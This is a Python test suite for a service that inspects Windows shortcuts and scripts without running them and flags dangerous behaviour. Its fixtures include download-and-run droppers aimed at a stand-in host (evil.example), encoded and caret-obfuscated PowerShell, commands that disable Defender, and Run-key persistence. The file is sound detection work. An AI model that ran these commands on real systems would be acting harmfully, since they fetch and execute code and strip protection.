"""Windows shortcuts and scripts: read, never run (script-inspection-v1)."""
import base64
import logging
import unittest

from scripts.file_samples import shortcut
from services import script_inspectors as si
from services.format_inspectors import inspect
from services.report_i18n import translate

POWERSHELL = r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'


def encoded(command):
    return base64.b64encode(command.encode('utf-16-le')).decode()


def titles(result):
    return [f['title'] for f in result['findings']]


def script(text, name='a.ps1', encoding='utf-8'):
    return inspect(text.encode(encoding), name, {'actual_type': 'txt'})


DROPPER = 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")'


class ShortcutTests(unittest.TestCase):
    def test_parses_target_arguments_and_icon(self):
        link = si.parse_shortcut(shortcut(POWERSHELL, '-nop -c "Write-Host hi"', r'C:\Docs\fatura.pdf,0', show=7))
        self.assertEqual(link['target'], POWERSHELL)
        self.assertEqual(link['arguments'], '-nop -c "Write-Host hi"')
        self.assertEqual(link['icon'], r'C:\Docs\fatura.pdf,0')
        self.assertEqual(link['show'], 'minimised')

    def test_encoded_download_is_decoded_and_flagged(self):
        result = inspect(shortcut(POWERSHELL, '-nop -w hidden -enc ' + encoded(DROPPER)), 'Fatura.pdf.lnk', {'actual_type': 'lnk'})
        self.assertEqual(result['format'], 'shortcut')
        self.assertEqual(titles(result), ['The shortcut runs a command', 'It downloads and runs a program',
                                          'The command is scrambled', 'It runs out of sight'])
        self.assertIn('evil.example', result['findings'][1]['detail'])
        self.assertEqual(result['urls'], ['http://evil.example/a.ps1'])
        self.assertIn('DownloadString', result['facts']['decoded'][0])
        self.assertTrue(result['raises_review'])
        self.assertEqual(result['row'], {'name': 'Shortcut target', 'state': 'warn', 'result': 'Downloads and runs'})

    def test_found_by_its_bytes_whatever_the_name(self):
        result = inspect(shortcut(r'C:\Windows\System32\cmd.exe', '/c start notepad'), 'fatura.pdf', {'actual_type': 'unknown'})
        self.assertEqual(result['format'], 'shortcut')
        self.assertEqual(titles(result), ['The shortcut runs a command'])
        self.assertIn('cmd.exe', result['findings'][0]['detail'])

    def test_padding_and_document_icon(self):
        result = inspect(shortcut(r'C:\Windows\System32\mshta.exe', ' ' * 200 + 'http://evil.example/x.hta', r'%SystemRoot%\fatura.pdf'),
                         'x.lnk', {'actual_type': 'lnk'})
        self.assertIn('The command is pushed out of view', titles(result))
        self.assertIn('It borrows a document’s icon', titles(result))

    def test_ordinary_shortcut_is_information_only(self):
        result = inspect(shortcut(r'C:\Program Files\Mozilla Firefox\firefox.exe'), 'Firefox.lnk', {'actual_type': 'lnk'})
        self.assertEqual(titles(result), ['It opens another file'])
        self.assertEqual(result['findings'][0]['detail'], 'This shortcut opens firefox.exe.')
        self.assertFalse(result['raises_review'])
        self.assertEqual(result['row']['state'], 'info')
        plain_folder = inspect(shortcut(r'C:\Windows\explorer.exe'), 'Explorer.lnk', {'actual_type': 'lnk'})
        self.assertFalse(plain_folder['raises_review'])

    def test_broken_shortcut_is_unavailable_not_an_error(self):
        result = inspect(shortcut(POWERSHELL, '-c x')[:90], 'x.lnk', {'actual_type': 'lnk'})
        self.assertEqual(result['status'], 'unavailable')
        self.assertEqual(result['row']['state'], 'na')


class ScriptTests(unittest.TestCase):
    def test_vbscript_dropper(self):
        result = script('Set s = CreateObject("WScript.Shell")\nSet x = CreateObject("MSXML2.XMLHTTP")\n'
                        'x.Open "GET", "http://evil.example/p.exe", False\ns.Run "p.exe", 0, False\n', 'odeme.vbs')
        self.assertEqual(titles(result), ['It downloads and runs a program', 'It runs out of sight'])
        self.assertEqual(result['row']['result'], 'Downloads and runs')

    def test_encoded_powershell(self):
        result = script('powershell -NoProfile -EncodedCommand ' + encoded(DROPPER), 'run.bat')
        self.assertIn('The command is scrambled', titles(result))
        self.assertIn('It downloads and runs a program', titles(result))
        self.assertEqual(result['urls'], ['http://evil.example/a.ps1'])

    def test_obfuscation_defender_and_startup(self):
        self.assertIn('It hides its code', titles(script('p^o^w^e^r^s^h^e^l^l -c "w^r^i^t^e^-^h^o^s^t x"', 'x.bat')))
        self.assertIn('It hides its code', titles(script('var a=String.fromCharCode(104);var b=String.fromCharCode(105);'
                                                         'var c=String.fromCharCode(33);eval(a+b+c);', 'x.js')))
        self.assertIn('It hides its code', titles(script('#@~^GQAAAA==v,Zi6EM^?D~E}Kx1.r', 'x.vbe')))
        self.assertIn('It tries to switch off protection', titles(script('Set-MpPreference -DisableRealtimeMonitoring $true', 'x.ps1')))
        self.assertIn('It starts itself with Windows',
                      titles(script(r'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d c:\x.exe', 'x.cmd')))

    def test_utf16_powershell_is_read(self):
        result = script('Invoke-WebRequest http://evil.example/x.exe -OutFile x.exe; Start-Process x.exe', 'x.ps1', 'utf-16')
        self.assertEqual(result['row']['result'], 'Downloads and runs')

    def test_everyday_scripts_raise_nothing(self):
        for name, text in (('backup.bat', '@echo off\r\nxcopy C:\\Users\\me\\Documents D:\\Backup /E /Y\r\necho done\r\n'),
                           ('clean.ps1', 'Get-ChildItem C:\\Temp | Remove-Item -Recurse\r\nWrite-Host "ok"'),
                           ('menu.js', 'document.querySelector("#menu").addEventListener("click", () => toggle());'),
                           ('docs.ps1', '# Help: https://learn.microsoft.com/powershell\r\nGet-Date')):
            with self.subTest(name=name):
                result = script(text, name)
                self.assertFalse(result['raises_review'], titles(result))
                self.assertNotEqual(result['row']['state'], 'warn')

    def test_an_admin_script_that_runs_commands_is_information(self):
        result = script('Start-Process notepad.exe', 'x.ps1')
        self.assertEqual(titles(result), ['It runs commands'])
        self.assertFalse(result['raises_review'])

    def test_a_program_named_like_a_script_is_not_read_as_text(self):
        self.assertIsNone(inspect(b'MZ\x90\x00' + b'\x00' * 64, 'x.js', {'actual_type': 'exe'}))


class ReportTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        logging.disable(logging.ERROR)
        from services.file_deep_analyzer import FileDeepAnalyzer
        cls.analyzer = FileDeepAnalyzer()

    @classmethod
    def tearDownClass(cls):
        logging.disable(logging.NOTSET)

    def report(self, content, name):
        from unittest import mock
        from services.file_report_view import plain_file_report
        with mock.patch('services.file_links.check_links', side_effect=lambda urls, lookup=None: {
                'status': 'checked', 'checked': 1, 'sites': 1, 'listed': [], 'lookalikes': []}):
            report = self.analyzer.comprehensive_analysis(content, name)
        return report, plain_file_report(report)

    def test_shortcut_file_type_and_row(self):
        report, plain = self.report(shortcut(POWERSHELL, '-enc ' + encoded(DROPPER)), 'Fatura.lnk')
        self.assertEqual(report['file_type']['actual_type'], 'lnk')
        self.assertEqual(report['verdict'], 'suspicious')
        self.assertNotIn('error', report['metadata'])
        rows = {c['name']: c['result'] for c in plain['checks']}
        self.assertEqual(rows['Shortcut target'], 'Downloads and runs')
        self.assertEqual(plain['actions'][0], 'Don’t open shortcuts that come by email or download. Open documents from the app they belong to.')

    def test_utf16_script_is_text(self):
        report, plain = self.report('Write-Host "hello"'.encode('utf-16'), 'hello.ps1')
        self.assertEqual(report['file_type']['actual_type'], 'txt')
        self.assertNotIn('File format could not be identified', report.get('missing_checks') or [])
        self.assertIn('Script behaviour', [c['name'] for c in plain['checks']])


class TranslationTests(unittest.TestCase):
    def test_every_sentence_has_turkish(self):
        results = [
            inspect(shortcut(POWERSHELL, '-w hidden -enc ' + encoded(DROPPER)), 'a.lnk', {'actual_type': 'lnk'}),
            inspect(shortcut(r'C:\Windows\System32\mshta.exe', ' ' * 200 + 'x', r'C:\fatura.pdf'), 'a.lnk', {'actual_type': 'lnk'}),
            inspect(shortcut(r'C:\Program Files\App\app.exe'), 'a.lnk', {'actual_type': 'lnk'}),
            inspect(shortcut('', ''), 'a.lnk', {'actual_type': 'lnk'}),
            inspect(shortcut(POWERSHELL, '-c "iwr http://evil.example/x"'), 'a.lnk', {'actual_type': 'lnk'}),
            inspect(shortcut(POWERSHELL, '-c "iwr $u"'), 'a.lnk', {'actual_type': 'lnk'}),
            inspect(shortcut(POWERSHELL, '-c x')[:90], 'a.lnk', {'actual_type': 'lnk'}),
            script('Start-BitsTransfer http://evil.example/x'), script('Start-BitsTransfer $u'),
            script('Invoke-WebRequest $u; Start-Process x'), script('p^o^w^e^r^s^h^e^l^l^ ^-^c', 'x.bat'),
            script('Set-MpPreference -ExclusionPath C:\\'), script('schtasks /create /tn x /tr y'),
            script('Start-Process x'), script('# https://example.com and https://example.org'), script('# https://example.com'),
            script('Write-Host hi'), script('Add-MpPreference -ExclusionPath C:\\'),
            script('powershell -enc ' + encoded('Write-Host hi')),
        ]
        texts = set()
        for result in results:
            texts.update([result['row']['name'], result['row']['result']])
            for finding in result['findings']:
                texts.update([finding['title'], finding['detail']])
        texts.update(['Don’t open shortcuts that come by email or download. Open documents from the app they belong to.',
                      'Don’t run scripts you didn’t write or ask for.', 'Turns off protection', 'Starts with Windows',
                      'Hidden commands', 'Downloads files', 'Runs a command'])
        for text in sorted(texts):
            with self.subTest(text=text):
                self.assertNotEqual(translate(text, 'tr'), text)


if __name__ == '__main__':
    unittest.main()
